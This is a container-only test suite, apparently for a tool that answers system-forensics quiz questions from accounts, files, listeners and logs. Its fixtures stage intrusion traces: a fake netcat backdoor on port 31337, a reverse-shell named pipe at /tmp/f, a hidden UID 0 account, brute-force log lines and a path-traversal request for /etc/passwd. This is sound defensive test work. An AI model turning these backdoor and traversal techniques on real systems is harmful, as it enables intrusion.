#!/usr/bin/env bash
# forensics-answer.py asked about real accounts, files, logs and listeners of a throwaway system: each question gets
# the right answer, or none when the evidence does not hold it. A wrong single answer is what --apply would write.
# It creates accounts and overwrites logs, so it runs only in a container. Run: bash tests/sh/test-forensics-answers.sh
REPO=$(cd "$(dirname "$0")/../.." && pwd)
[[ ${CP_TEST_SANDBOX:-} == 1 || -e /.dockerenv || -e /run/.containerenv || -n ${container:-} ]] || { echo "SKIP forensics-answers (not a container)"; exit 0; }
[[ $EUID == 0 ]] && command -v python3 >/dev/null && command -v dpkg >/dev/null || { echo "SKIP forensics-answers (needs root, python3 and dpkg)"; exit 0; }
exec python3 -I -B - "$REPO" <<'PY'
import base64, codecs, glob, grp, gzip, hashlib, importlib.util, io, os, pwd, re, shutil, sqlite3, struct, subprocess, sys, tempfile, time, zipfile

REPO = sys.argv[1]
sys.argv = ["forensics-answer.py"]
spec = importlib.util.spec_from_file_location("fa", REPO + "/forensics-answer.py")
fa = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fa)
passed = failed = 0


def eq(name, want, got):
    global passed, failed
    if want == got:
        passed += 1
    else:
        failed += 1
        print(f"FAIL {name}\n  expected: {want!r}\n  actual:   {got!r}")


def ask(q):
    """What main() would take as the answers: the first matching kind that returns something."""
    for rx, fn in fa.KINDS:
        if re.search(rx, q, re.I):
            try:
                ans = fn(q)[0]
            except Exception as e:
                ans = []
                print(f"  note: {fn.__name__} raised {type(e).__name__}: {e}")
            if ans:
                return list(ans)
    return []


def w(path, data, mode=None):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    data = data.encode() if isinstance(data, str) else data
    with (gzip.open if path.endswith(".gz") else open)(path, "wb") as f:
        f.write(data)
    if mode:
        os.chmod(path, mode)
    return path


def run(*cmd):
    return subprocess.run(cmd, capture_output=True, text=True, errors="replace")


def question(n, text):
    return w(f"{D}/Forensics Question {n}.txt", "Forensics Question\n" + "=" * 79 + f"\n{text}\nANSWER: <Type Answer Here>\n")


def run_main(files, apply=False, show=False):
    """main() with a stdout that refuses what is not UTF-8, as a desktop terminal's does. -> (exit code or error, text)"""
    fa.FILES, fa.APPLY, fa.SHOW = files, apply, show
    buf, old = io.BytesIO(), sys.stdout
    sys.stdout = out = io.TextIOWrapper(buf, encoding="utf-8", errors="strict", write_through=True)
    try:
        try:
            rc = fa.main()
        except BaseException as e:
            rc = f"{type(e).__name__}: {e}"
    finally:
        sys.stdout = old
    fa.EV_CLOCK.update(start=None, deadline=None)
    return rc, (out.flush(), buf.getvalue())[1].decode("utf-8", "replace")


def answer_in(path):
    return open(path, "rb").read().decode("utf-8", "surrogateescape").split("ANSWER: ")[-1].strip()


D = tempfile.mkdtemp(prefix="fq-")
for u, uid in (("bob", 1000), ("carol", 1001), ("dave", 1002)):
    run("useradd", "-m", "-u", str(uid), "-s", "/bin/bash", u)
fa.authorized_users = lambda keys=(): set()
real_journal = fa.journal
fa.journal = lambda args="": ""   # no systemd here; the tests that need a journal set their own


def logfile(name, text):
    """/var/log/NAME alone: its rotated copies and the other sign-in logs are removed first."""
    for f in glob.glob("/var/log/" + name + "*"):
        os.remove(f)
    return w("/var/log/" + name, text)


# ---- a file name that is not UTF-8, a question file that is not there: the questions after it are still handled
w(b"/home/carol/Music/Beyonc\xe9.mp3".decode("utf-8", "surrogateescape"), "x")
q1 = question(1, "When did the account carol last change a file?")
q2 = question(2, "What is the SHA-256 hash of /etc/hostname ?")
rc, out = run_main([q1, D + "/none.txt", D, q2])
eq("look-only run with an odd file name ends normally", 0, rc)
eq("... and reaches the last question", True, hashlib.sha256(open("/etc/hostname", "rb").read()).hexdigest() in out)
eq("--show with an odd file name", 0, run_main([q1, q2], show=True)[0])
rc, out = run_main([D + "/none.txt", D, q2], apply=True)
eq("--apply: a missing question file does not stop the next one", (0, hashlib.sha256(open("/etc/hostname", "rb").read()).hexdigest()), (rc, answer_in(q2)))
w(b"/srv/share/caf\xe9.dat".decode("utf-8", "surrogateescape"), "x")
q3 = question(3, "Which file holds the menu?")
kinds, fa.KINDS = fa.KINDS, [(r"menu", lambda q: ([b"/srv/share/caf\xe9.dat".decode("utf-8", "surrogateescape")], "test"))]
rc, out = run_main([q3], apply=True)
eq("an answer that is not UTF-8 is written, the file is not emptied", (0, b"/srv/share/caf\xe9.dat"),
   (rc, open(q3, "rb").read().split(b"ANSWER: ")[-1].strip()))
fa.KINDS = [(r"menu", lambda q: (["\n"], "test"))]
q3 = question(3, "Which file holds the menu?"); before = open(q3, "rb").read()
run_main([q3], apply=True)
eq("an empty value is no answer", before, open(q3, "rb").read())
fa.KINDS = [(r"menu", lambda q: (["tea"], "test"))]
q3 = w(D + "/Forensics Question 3.txt", b"Forensics Question\n" + b"=" * 79 + b"\nWhich caf\xe9 has the menu?\nANSWER: <Type Answer Here>\n")
os.chown(q3, 1000, 1000); os.chmod(q3, 0o640)
run_main([q3], apply=True)
eq("a question file in another encoding keeps its bytes, owner and mode", (b"\nWhich caf\xe9 has the menu?\nANSWER: tea\n", 1000, 0o640),
   (open(q3, "rb").read().split(b"=" * 79)[1], os.stat(q3).st_uid, os.stat(q3).st_mode & 0o777))
fa.KINDS = kinds

# ---- a named pipe (the usual "mkfifo /tmp/f" shell leaves one) does not stop the run: opening one waits for ever
import signal
class Waited(BaseException):
    pass
def too_long(*_):
    raise Waited()
signal.signal(signal.SIGALRM, too_long)
os.mkfifo("/tmp/f"); os.mkfifo("/home/bob/pipe.txt"); os.mkfifo("/home/bob/pipe.xmp")
for name, call in (("Basic header", lambda: fa.s_basic_auth("Which password is in the HTTP Basic header?")), ("chronyc report", lambda: fa.s_chronyc_clients("chronyc clients")),
                   ("SNMP community", lambda: fa.s_snmp_community("Which SNMP community can write?")), ("encoded script", lambda: fa.s_ps_encoded_host("Which host?")),
                   ("photo sidecar", lambda: fa.s_xmp_creator("Who is the creator?")), ("decode", lambda: fa.s_decode("Decode the file /home/bob/pipe.txt"))):
    signal.alarm(8)
    try:
        call(); res = "ended"
    except Waited:
        res = "waited for the pipe"
    signal.alarm(0)
    eq("a named pipe in a home and in /tmp: " + name, "ended", res)
for f in ("/tmp/f", "/home/bob/pipe.txt", "/home/bob/pipe.xmp"):
    os.remove(f)

# ---- one odd byte in a compressed log does not hide the log
fails = "".join(f"Dec  1 10:00:0{i} pc sshd[50]: Failed password for root from 203.0.113.7 port 5{i} ssh2\n" for i in range(5))
logfile("auth.log", "Dec  2 10:00:00 pc sshd[51]: Failed password for root from 198.51.100.5 port 5 ssh2\n")
w("/var/log/auth.log.2.gz", fails.encode() + b"Dec  1 10:01:00 pc login[7]: FAILED LOGIN for \xe9l\n")
eq("a compressed log with a Latin-1 byte is read", ["203.0.113.7"], ask("Which IP address made the most failed login attempts?"))

# ---- listeners: the question's own port number is not the answer, and a named service is not the backdoor
shutil.copy2(shutil.which("python3"), "/usr/local/bin/ncat")
for n in ("vsftpd",):
    shutil.copy2(shutil.which("python3"), "/opt/" + n)
SERVE = "import socket,sys,time\ns=[]\nfor p in sys.argv[1:]:\n k=socket.socket(); k.setsockopt(1,2,1); k.bind(('127.0.0.1',int(p))); k.listen(); s.append(k)\ntime.sleep(90)\n"
w("/opt/serve.py", SERVE, 0o755)
PYENV = {"PYTHONHOME": sys.base_prefix, "PATH": "/usr/bin:/bin"}
# as root: a container may not look into another account's process
nc = subprocess.Popen(["/usr/local/bin/ncat", "-c", SERVE, "31337"], cwd="/", env=PYENV)
ftp = subprocess.Popen(["/opt/vsftpd", "-c", SERVE, "2121"], cwd="/", env=PYENV)
time.sleep(1.5)
if not {"31337", "2121"} <= {l[0] for l in fa.listeners()}:
    print("SKIP listeners (no ss, or the stand-ins did not start)")
else:
    eq("port of the backdoor", ["31337"], ask("Which TCP port does the backdoor listen on?"))
    eq("... named as netcat", ["31337"], ask("Something started a netcat listener. Give its port number."))
    eq("path of the program on a given port", ["/usr/local/bin/ncat"], ask("A backdoor is listening on port 31337. What is the full path of the program that listens?"))
    eq("account of the program on a given port", ["root"], ask("A backdoor is listening on port 31337. Which user account does it run as?"))
    eq("process ID on a given port", [str(nc.pid)], ask("A backdoor is listening on port 31337. What is the process ID (PID)?"))
    eq("a story about a process, then the port", ["31337"], ask("Find the process that opens a netcat listener at boot. Which port does it use?"))
    eq("nothing listens on the given port", [], ask("A backdoor was listening on port 4444. Which user account did it run as?"))
    eq("port of a service that is not running", [], ask("On which TCP port does the Apache web server listen?"))
    eq("samba is a named service too", [], ask("What port does the Samba file server use?"))
    eq("the FTP server's own port", ["2121"], ask("What port does the FTP service use?"))
    ev = "\n".join(fa.evidence_lines("A backdoor is listening on port 31337. What is it?"))
    eq("evidence: the listener with program and account", True, "account root" in ev and "program /usr/local/bin/ncat" in ev and "2121" not in ev)
for p in (nc, ftp):
    p.kill(); p.wait()
sc = subprocess.Popen([sys.executable, "/opt/serve.py", "8099"], cwd="/")
time.sleep(1)
if "8099" in {l[0] for l in fa.listeners()}:
    eq("the script that listens, not its interpreter", ["/opt/serve.py"], ask("What is the full path of the script that is listening on port 8099?"))
sc.kill(); sc.wait()

# ---- names: words like "list" are accounts and groups too, but are not what the question means
run("groupadd", "-g", "1500", "developers"); run("groupadd", "-g", "4321", "divers"); run("groupadd", "-g", "1600", "finance")
run("usermod", "-aG", "developers", "bob"); run("usermod", "-aG", "developers", "carol"); run("usermod", "-g", "1500", "dave")
run("useradd", "-o", "-u", "0", "-g", "0", "-M", "toor2"); run("useradd", "-u", "1337", "-M", "mallory")
eq("members of a group, not of 'list'", ["bob", "carol", "dave"], ask("Please list the members of the group developers."))
eq("... named before the word group", ["bob", "carol", "dave"], ask("Which users are in the developers group?"))
eq("a group whose name is a common word, named as a group", [], [m for m in ask("Who are the members of the mail group?") if m != "mail"])
eq("UID, not that of 'list'", ["1002"], ask("From the list of accounts, what is the UID of dave?"))
eq("UID of an account at the start of a sentence", ["1000"], ask("Bob forgot his number. What is his UID?"))
eq("gid in small letters", ["1500"], ask("What is the gid of dave?"))
eq("GID of a group", ["4321"], ask("What is the GID of the divers group?"))
eq("from the UID to the name", ["mallory"], ask("Which user account has the UID 1337?"))
eq("the other account with UID 0", ["toor2"], ask("Which account other than root has UID 0?"))
eq("... the word second says the same", ["toor2"], ask("A second account has UID 0. What is its name?"))
eq("UID of an account whose name is a word", [str(pwd.getpwnam("mail").pw_uid)], ask("What is mail's UID?"))
eq("a UID nobody has", [], ask("Which user account has the UID 7777?"))

# ---- owner questions: user, group, id, or the file somebody owns
w("/srv/share/payroll.xlsx", "x"); run("chown", "bob:finance", "/srv/share/payroll.xlsx")
w("/srv/share/nobody.dat", "x"); os.chown("/srv/share/nobody.dat", 45454, 45454)
eq("owner", ["bob"], ask("Which user owns the file /srv/share/payroll.xlsx?"))
eq("owning group", ["finance"], ask("Which group owns the file /srv/share/payroll.xlsx?"))
eq("UID of the owner", ["1000"], ask("What is the UID of the owner of /srv/share/payroll.xlsx?"))
eq("the file bob owns, not the folder's owner", ["payroll.xlsx"], ask("Which file in /srv/share is owned by bob?"))
eq("the group that owns a file", ["finance"], ask("What is the name of the group that owns /srv/share/payroll.xlsx?"))
eq("a file named beside its folder", ["bob"], ask("Who owns the file payroll.xlsx in /srv/share?"))
eq("... and one that is not there", [], ask("Who owns the file gone.xlsx in /srv/share?"))
eq("the folder's own owner", ["root"], ask("Who owns the folder /srv/share?"))
eq("the owner of a folder that holds the file", ["root"], ask("Who owns the folder /srv/share that holds payroll.xlsx?"))
eq("no file of that owner", [], ask("Which file in /srv/share is owned by carol?"))
eq("owner without an account", ["45454"], ask("Who is the owner of /srv/share/nobody.dat?"))

# ---- packages: the program the question means, under either spelling of a merged /usr
w("/opt/tools/scan", "#!/bin/sh\n", 0o755)
eq("package of a program, not of dpkg", ["openssl"], ask("Use dpkg to find out which package installed the openssl program."))
eq("package that owns a path", ["openssl"], ask("Which package owns the file /usr/bin/openssl?"))
eq("a file of no package is not answered from another word", [], ask("Which package does the file /opt/tools/scan belong to?"))
eq("the package that contains a tool", ["openssl"], ask("What is the name of the package that contains the openssl utility?"))
for words in ("Which package provides a service that sorts the date of all users?", "Which package was installed as a free test of a new script?"):
    eq("everyday words are no programs: " + words, [], ask(words))
eq("... unless named as one", ["coreutils"], ask("Which package does the sort command belong to?"))
eq("package of ls", ["coreutils"], ask("Which package provides the ls command?"))
eq("package of /usr/bin/bash", True, fa.is_pkg_path("/usr/bin/bash") and fa.is_pkg_path("/bin/bash"))
os.symlink("/bin/bash", "/etc/alternatives/shx"); os.symlink("/etc/alternatives/shx", "/usr/bin/shx")
eq("package behind an alternatives link", ["bash"], ask("Which package does the file /usr/bin/shx belong to?"))
for p in ("/bin/ls", "/usr/bin/ls", "/usr/bin/shx"):
    eq("helper: package of " + p, False, "no package" in run("bash", REPO + "/forensics-helpers.sh", "pkg", p).stdout)
eq("helper: a file of no package", "/opt/tools/scan belongs to no package\n", run("bash", REPO + "/forensics-helpers.sh", "pkg", "/opt/tools/scan").stdout)

# ---- sign-in logs: who failed, who got in, and how often
AUTH = "".join(f"Dec  3 09:00:0{i} pc sshd[70]: Failed password for root from 45.9.1.7 port 40{i} ssh2\n" for i in range(4)) + \
    "Dec  3 09:10:00 pc sshd[71]: Failed password for bob from 198.51.100.7 port 501 ssh2\n" \
    "Dec  3 09:10:02 pc sshd[71]: message repeated 2 times: [ Failed password for bob from 198.51.100.7 port 501 ssh2]\n" \
    "Dec  3 09:20:00 pc sshd[72]: Accepted password for bob from 10.0.0.21 port 700 ssh2\n"
logfile("auth.log", AUTH)
BRUTE = "The auth log shows a brute-force attack on SSH. Which IP address made the failed login attempts?"
for src in ("log", "log and journal"):
    if src != "log":
        fa.journal = lambda args="": AUTH
        w("/usr/local/bin/journalctl", "#!/bin/sh\ncat /var/log/auth.log\n", 0o755)
    eq(f"brute force address ({src})", ["45.9.1.7"], ask(BRUTE))
    eq(f"address an account signed in from ({src})", ["10.0.0.21"], ask("From which IP address did the user bob log in?"))
    eq(f"address an intruder got in from ({src})", ["10.0.0.21"], ask("From which IP address did the intruder finally log in after the failures?"))
    eq(f"who tried to log in ({src})", ["45.9.1.7"], ask("Which IP address tried to log in as root over and over?"))
    eq(f"an account that never signed in ({src})", [], ask("In the auth log, from which IP address did carol sign in?"))
    eq(f"failed attempts of one address ({src})", ["4"], ask("How many failed login attempts came from 45.9.1.7?"))
    eq(f"... with a repeated line ({src})", ["3"], ask("How many failed SSH login attempts came from 198.51.100.7?"))
    eq(f"failed attempts on one account ({src})", ["3"], ask("How many failed login attempts were made against the account bob?"))
    eq(f"failed attempts, no address given ({src})", ["4"], ask("How many failed SSH login attempts did the outside address make?"))
    eq(f"an address that is not in the log ({src})", [], ask("How many failed login attempts came from 192.0.2.99?"))
    eq(f"all failed attempts of the log ({src})", ["7"], ask("How many failed SSH login attempts are recorded in the auth log in total?"))
    eq(f"one account's attempts from one address ({src})", [], ask("How many failed login attempts against the account bob came from 45.9.1.7?"))
    eq(f"who tried one account ({src})", ["198.51.100.7"], ask("Which IP address tried to log in as bob over and over?"))
    eq(f"where an account was accessed from ({src})", ["10.0.0.21"], ask("From which IP address was bob's account accessed after the failed attempts?"))
os.remove("/var/log/auth.log")
eq("no log file: the journal alone is read", ["4"], ask("How many failed login attempts came from 45.9.1.7?"))
fa.journal = lambda args="": ""
os.remove("/usr/local/bin/journalctl")
logfile("auth.log", "".join(f"Dec  3 09:0{i}:00 pc sshd[8{i}]: {t}\n" for i in range(4) for t in (
    f"Invalid user x{i} from 203.0.113.5 port 1", "pam_unix(sshd:auth): authentication failure; logname= uid=0 rhost=203.0.113.5",
    f"Failed password for invalid user x{i} from 203.0.113.5 port 1 ssh2")) +
    "".join(f"Dec  3 09:1{i}:00 pc sshd[90]: Failed password for root from 45.9.1.7 port 1 ssh2\n" for i in range(7)))
eq("a tried name that is an ordinary word", ["45.9.1.7"], (logfile("auth.log", open("/var/log/auth.log").read() + "Dec  3 09:30:00 pc sshd[91]: Failed password for invalid user user from 203.0.113.80 port 1 ssh2\n"),
   ask("Which IP address made the most failed attempts to log in to the user accounts?"))[1])
eq("attempts are counted, not their log lines", ["45.9.1.7"], ask(BRUTE))

# ---- web server logs
def hit(ip, path, code=200):
    return f'{ip} - - [03/Dec/2026:10:00:00 +0000] "GET {path} HTTP/1.1" {code} 10 "-" "x"\n'
logfile("apache2/access.log", hit("45.9.1.7", "/admin/login.php", 401) * 4 + hit("192.168.1.20", "/admin/login.php") + hit("192.168.1.20", "/files/price-list.zip"))
eq("401 lines are counted once", ["4"], ask("The Apache access log shows an address guessing a password. How many failed login attempts (status 401) were there?"))
eq("address with the most requests for a path", ["45.9.1.7"], ask("In the Apache access log, which IP address requested /admin/login.php the most times?"))
eq("address of a backup download", ["192.168.1.20"], ask("In the Apache access log, which IP address downloaded an archive?"))
for words in ("made the most recent request", "downloaded the most data"):
    eq("no count of requests: " + words, [], ask(f"In the Apache access log, which IP address {words}?"))
eq("a web log question the log does not answer", [], ask("In the Apache access log, which IP address used the oldest browser?"))
w("/var/log/apache2/access.log.1", hit("198.51.100.9", "/db-backup.sql") + hit("198.51.100.9", "/admin/", 401) * 3)
eq("rotated web log: not the live file as well", ["198.51.100.9"], ask("In the older, rotated Apache access log, which IP address downloaded a database backup?"))
eq("rotated web log: count", ["3"], ask("In the rotated Apache access log, how many failed login attempts (status 401) are there?"))

# ---- "folder" does not mean an older log
logfile("nginx/access.log", hit("45.9.1.7", "/static/../../../../etc/passwd"))
w("/var/log/nginx/access.log.1", hit("45.9.1.8", "/static/../../../../etc/issue", 404))
eq("a question with the word folder reads the live log, and a refused request read nothing", ["/etc/passwd"],
   ask("A path traversal request tricked the web server into reading a file outside its folder. Which file was read?"))
os.remove("/var/log/nginx/access.log.1")
eq("... and answers from it", ["/etc/passwd"],
   ask("A path traversal request tricked the web server into reading a file outside its folder. Which file was read?"))
eq("older, compressed, previous logs", [True, True, True, False, False], [getattr(fa, "wants_rotated", bool)(x) for x in (
    "an older log", "the rotated log", "the previous mail log", "the shared folder", "the previous administrator")])

# ---- DNS log: the desktop's own look-ups, and a log longer than 2 MB
dq = lambda n, name, ip: f"Dec  3 10:00:00 dnsmasq[9]: query[A] {name} from {ip}\n" * n
logfile("dnsmasq.log", dq(12, "connectivity-check.ubuntu.com", "192.168.1.20") + dq(6, "beacon.cold-store.example", "192.168.1.33"))
DNS = "The dnsmasq log shows one device asking again and again for a name outside the network. "
eq("repeated name, not the connectivity check", ["beacon.cold-store.example"], ask(DNS + "Which name did it ask for?"))
eq("... and who asked", ["192.168.1.33"], ask(DNS + "Which IP address asked?"))
logfile("dnsmasq.log", dq(3, "www.shop.example", "192.168.1.20") + "".join(f"Dec  3 10:00:00 dnsmasq[9]: query[A] host{i}.site.example from 192.168.1.21\n" for i in range(38000)) +
        dq(500, "beacon.cold-store.example", "192.168.1.33"))
eq("the end of a long log is read", ["beacon.cold-store.example"], ask(DNS + "Which name did it ask for?"))
os.remove("/var/log/dnsmasq.log")

# ---- "an outside address" in the story is not what is asked for
logfile("xferlog", "Thu Dec  3 10:00:00 2026 1 203.0.113.9 120 /srv/ftp/hr/payroll.csv b _ o a anon@ ftp 0 * c\n")
FTP = "The FTP transfer log shows an outside address downloading a file. "
eq("file of an FTP download", ["payroll.csv"], ask(FTP + "What is the name of that file? ( EXAMPLE: report.txt )"))
eq("... without an EXAMPLE", ["payroll.csv"], ask(FTP + "What is the name of that file?"))
eq("... its full path", ["/srv/ftp/hr/payroll.csv"], ask(FTP + "Give the full path. ( EXAMPLE: /srv/data/file.txt )"))
eq("... the address when it is asked", ["203.0.113.9"], ask(FTP + "What is the IP address?"))
eq("... asked with more words", ["203.0.113.9"], ask(FTP + "What is the outside client's source IP address?"))
eq("... a file an address took", ["payroll.csv"], ask("The FTP transfer log shows a download. Which file did the outside address take?"))
logfile("rsyncd.log", "2026/12/03 10:00:00 [44] rsync on backup/staff.db from UNDETERMINED (203.0.113.9) total size 10\n")
rows = [m.groups() for m in fa.RSYNCD_XFER_RE.finditer(open("/var/log/rsyncd.log").read())]
eq("the sample is an rsync transfer line", 1, len(rows))
RS = "The rsync daemon's log shows an outside address downloading. "
eq("file of an rsync download", True, all(v.endswith("staff.db") for v in ask(RS + "Which file did it take?") or ["-"]))
eq("... the address when it is asked", ["203.0.113.9"], ask(RS + "Which IP address was it?"))
logfile("samba/log.smbd", "  KALI (ipv4:203.0.113.66:5000) connect to service staff initially as user nobody (uid=65534, gid=65534) (pid 9)\n")
eq("NetBIOS name of a guest", ["KALI"], ask("The Samba log shows a guest opening the staff shared folder from an outside address. What NetBIOS machine name did the client give?"))

# ---- the outsiders are the public addresses, also when there are more of them or they come more often
logfile("syslog", "".join(f"Dec  3 10:00:0{i} pc snmpd[5]: Received SNMP packet(s) from UDP: [{ip}]:4000\n" for i, ip in enumerate(("192.168.1.10", "203.0.113.5", "203.0.113.6"))))
eq("outsiders of one /24", ["203.0.113.5", "203.0.113.6"], ask("The system log shows snmpd answering requests from an address outside the network. Which IP address?"))
con = lambda ip, name: f"1760000000: New client connected from {ip}:40112 as {name} (p2, c1, k60).\n"
logfile("mosquitto/mosquitto.log", con("192.168.1.30", "sensor-01") + con("198.51.100.77", "ghost") * 5)
eq("an outsider that reconnects", ["ghost"], ask("The Mosquitto log shows a client from outside the network. What client ID did it use?"))

# ---- mail sign-ins: the process ID in brackets is no address
SASL = "The mail log shows an address failing SASL logins again and again before one worked. Which mailbox user did it get into?"
bad = "Dec  3 10:00:00 mx postfix/smtpd[1234]: warning: unknown[203.0.113.9]: SASL LOGIN authentication failed: UGFzc3dvcmQ6\n"
logfile("mail.log", bad * 3 + "Dec  3 10:01:00 mx postfix/smtpd[1240]: A1: client=unknown[203.0.113.9], sasl_method=LOGIN, sasl_username=dana\n"
        "Dec  3 10:02:00 mx postfix/smtpd[1234]: A2: client=pc1[192.168.1.20], sasl_method=PLAIN, sasl_username=alice\n")
eq("mailbox an address got into (Postfix)", ["dana"], ask(SASL))
for pid in ("", "[812]"):
    dv = f"Dec  3 10:00:00 mx dovecot{pid}: imap-login: "
    fail = dv + "Disconnected (auth failed, 3 attempts in 9 secs): user=<dana>, method=PLAIN, rip=203.0.113.9, lip=192.168.1.2\n"
    lan = dv + "Login: user=<alice>, method=PLAIN, rip=192.168.1.20, lip=192.168.1.2, mpid=9\n"
    logfile("mail.log", fail + lan)
    eq(f"a login from the LAN is not the attacker's (Dovecot{pid})", [], ask(SASL))
    logfile("mail.log", fail + lan + dv + "Login: user=<dana>, method=PLAIN, rip=203.0.113.9, lip=192.168.1.2, mpid=9\n")
    eq(f"mailbox an address got into (Dovecot{pid})", ["dana"], ask(SASL))

# ---- where a file is, and the folder that holds it
w("/home/carol/Music/holiday.mp3", "x")
os.remove(b"/home/carol/Music/Beyonc\xe9.mp3")
eq("folder of a file", ["/home/carol/Music"], ask("What is the absolute path of the directory containing the file 'holiday.mp3'?"))
eq("path of the file itself", ["/home/carol/Music/holiday.mp3"], ask("What is the absolute path of the file 'holiday.mp3'?"))
eq("a file name that is only the EXAMPLE", [], ask("What is the full path of the hidden notes? ( EXAMPLE: /srv/holiday.mp3 )"))
for words in ("What is the absolute path of the directory containing the prohibited MP3 files?", "In which folder are the .mp3 files?",
              "Where are the unauthorized music files? Give the full path of the directory.", "What is the path of the directory that contains prohibited media files?"):
    eq("folder of a file type: " + words, ["/home/carol/Music"], ask(words))
eq("where one file of a type is", ["/home/carol/Music/holiday.mp3"], ask("Where is the prohibited MP3 file?"))
w("/srv/media/stash/two.mp3", "x"); fa.EV_CACHE.clear()
eq("two folders with such files: no single answer", [], ask("What is the absolute path of the directory containing the prohibited MP3 files?"))
ev = "\n".join(fa.evidence_lines("What is the absolute path of the directory containing the prohibited MP3 files?"))
eq("evidence: both folders", True, "/srv/media/stash/" in ev and "/home/carol/Music/" in ev)
os.remove("/srv/media/stash/two.mp3"); fa.EV_CACHE.clear()

# ---- checksums: the algorithm asked for, the file that has one, and a stored hash that is no checksum question
w("/srv/share/report.dat", "hello\n")
sums = {a: hashlib.new(a, b"hello\n").hexdigest() for a in ("md5", "sha1", "sha224", "sha256", "sha384", "sha512")}
for words, a in (("SHA384", "sha384"), ("SHA 1", "sha1"), ("SHA-256", "sha256"), ("sha512sum", "sha512"), ("MD5", "md5")):
    eq(words + " of a file", [sums[a]], ask(f"What is the {words} hash of the file /srv/share/report.dat?"))
eq("no algorithm named, the EXAMPLE is an MD5", [sums["md5"]], ask("What is the hash of the file /srv/share/report.dat? ( EXAMPLE: " + "0a" * 16 + " )"))
eq("no algorithm named at all", [], ask("What is the hash of the file /srv/share/report.dat?"))
eq("checksum of a file named beside its folder", [sums["md5"]], ask("What is the MD5 hash of the file report.dat located in /srv/share?"))
eq("file with a given hash", ["report.dat"], ask(f"Which file under /srv/share has the SHA256 hash {sums['sha256']}?"))
eq("... its path", ["/srv/share/report.dat"], ask(f"What is the full path of the file with the MD5 hash {sums['md5']}?"))
w("/home/bob/hash.txt", "5f4dcc3b5aa765d61d8327deb882cf99\n")
eq("a stored hash to crack", [], ask("The file /home/bob/hash.txt contains an MD5 hash. What is the original password?"))
w("/opt/tools/crackme.sh", "hello\n")
for f in ("the file /opt/tools/crackme.sh", "the password cracking tool /opt/tools/crackme.sh"):
    eq("checksum of " + f, [sums["md5"]], ask(f"What is the MD5 hash of {f}?"))
eq("the type of a stored hash", [], ask("What type of hash protects the passwords in /etc/shadow?"))

# ---- decoding
b64 = lambda s: base64.b64encode(s.encode()).decode()
eq("Caesar text in quotes", ["The eagle has landed"], ask("Decode this Caesar cipher message: 'Wkh hdjoh kdv odqghg'"))
eq("Caesar text that reads as nothing", [], ask("Decode this Caesar cipher message: 'Xq zzkj wvvp'"))
eq("ROT13 text after an apostrophe", ["Meet me at noon"], ask("A note on bob's desk holds a ROT13 message, 'Zrrg zr ng abba'. What does it say?"))
eq("base64 made with echo", ["the eagle lands at noon"], ask("Decode this base64 string: " + b64("the eagle lands at noon\n")))
eq("base64 twice", ["lighthouse keeper"], ask("Decode this string: " + b64(b64("lighthouse keeper"))))
eq("said to be encoded twice, one layer found", [], ask("This string was base64 encoded twice, decode it: " + b64("lighthouse keeper")))
w("/home/bob/msg.txt", b64("meet at pier nine\n") + "\n")
eq("base64 file made with echo", ["meet at pier nine"], ask("The file /home/bob/msg.txt is encoded. Decode it."))
eq("hexadecimal string", ["lighthouse"], ask("What is the plain text of this hexadecimal string? " + "lighthouse".encode().hex()))
eq("binary message", ["hi there"], ask("What is the plain text of this binary message? " + " ".join(f"{b:08b}" for b in b"hi there")))
eq("ASCII codes", ["hello"], ask("What text do these ASCII codes spell? " + " ".join(str(b) for b in b"hello")))
q4 = question(4, "Decode this base64 string: " + b64("first line\nsecond line\n"))
rc, out = run_main([q4], apply=True)
eq("a text of two lines stays one ANSWER line", (0, "first line second line"), (rc, answer_in(q4)))
rc, out = run_main([question(5, "Decode this: " + b64("the eagle lands at noon"))], show=True)
eq("evidence: the question's own text decoded", True, "the eagle lands at noon" in out)

# ---- apt history and DHCP leases: only for the question they answer
logfile("apt/history.log", "\nStart-Date: 2026-12-01  10:00:00\nCommandline: apt install nmap\nRequested-By: carol (1001)\nInstall: nmap:amd64 (7.93)\nEnd-Date: 2026-12-01  10:00:09\n")
eq("package from the apt history", ["nmap"], ask("The apt history shows a package installed by an account that is not on the staff list. Which package?"))
for words in ("What version of the openssl package is installed on this system?", "On what date was the package nmap installed?",
              "Use dpkg to find out which package installed the mawk program."):
    eq("not an apt history question: " + words, False, "nmap" in ask(words))
w("/var/lib/NetworkManager/internal-x.lease", "ADDRESS=192.168.7.44\nNETMASK=255.255.255.0\nSERVER_ADDRESS=192.168.7.1\n")
eq("address leased to this machine", ["192.168.7.44"], ask("Which IP address did the DHCP server lease to this machine?"))
eq("... and the server", ["192.168.7.1"], ask("Which DHCP server gave this machine its lease?"))

# ---- certificates: the file named, the field named, subject or issuer
def cert(path, subj, days="30"):
    w(path, "")
    run("openssl", "req", "-newkey", "rsa:2048", "-nodes", "-subj", subj, "-keyout", D + "/k", "-out", D + "/csr")
    return run("openssl", "x509", "-req", "-in", D + "/csr", "-CA", D + "/ca.crt", "-CAkey", D + "/ca.key", "-CAcreateserial", "-days", days, "-out", path)
run("openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "30", "-subj", "/O=Quick Issuer Ltd/CN=Quick CA", "-keyout", D + "/ca.key", "-out", D + "/ca.crt")
cert("/srv/www/tls/shop.crt", "/O=Shop Ltd/CN=shop.test.lan"); cert("/usr/local/share/ca-certificates/office.crt", "/O=Office/CN=office-ca.lan")
eq("CN of the certificate named by path", ["shop.test.lan"], ask("What is the common name (CN) of the certificate /srv/www/tls/shop.crt?"))
eq("CN of the organization's certificate", ["shop.test.lan"], ask("What is the common name (CN=) of the organization's web certificate in /srv/www/tls?"))
eq("organization of a certificate", ["Shop Ltd"], ask("Which organization is named in the certificate in /srv/www/tls?"))
eq("who issued it", ["Quick Issuer Ltd"], ask("Which organization issued the certificate in /srv/www/tls?"))

# ---- the value after a noun is no verb or preposition
eq("code after 'changed to'", "4471", fa.pick_from_sentence("Which code was set? ( EXAMPLE: 1234 )", "door code changed to 4471 by admin"))
eq("password after 'set to'", "Heron7", fa.pick_from_sentence("Which password was set?", "password set to Heron7 for guest"))
eq("number after 'dialled was'", "7741", fa.pick_from_sentence("What number was it?", "number dialled was 7741"))
eq("two-word noun", "4471", fa.pick_from_sentence("Which door code was set?", "door code changed to 4471 by admin"))
rot = lambda s: codecs.encode(s, "rot13")
note = "The password is swordfish and the meeting is at noon"
eq("the whole decoded message", note, fa.rotation_answer("What is the decoded message?", rot(note)))
eq("... one word of it", "swordfish", fa.rotation_answer("What is the password?", rot(note)))
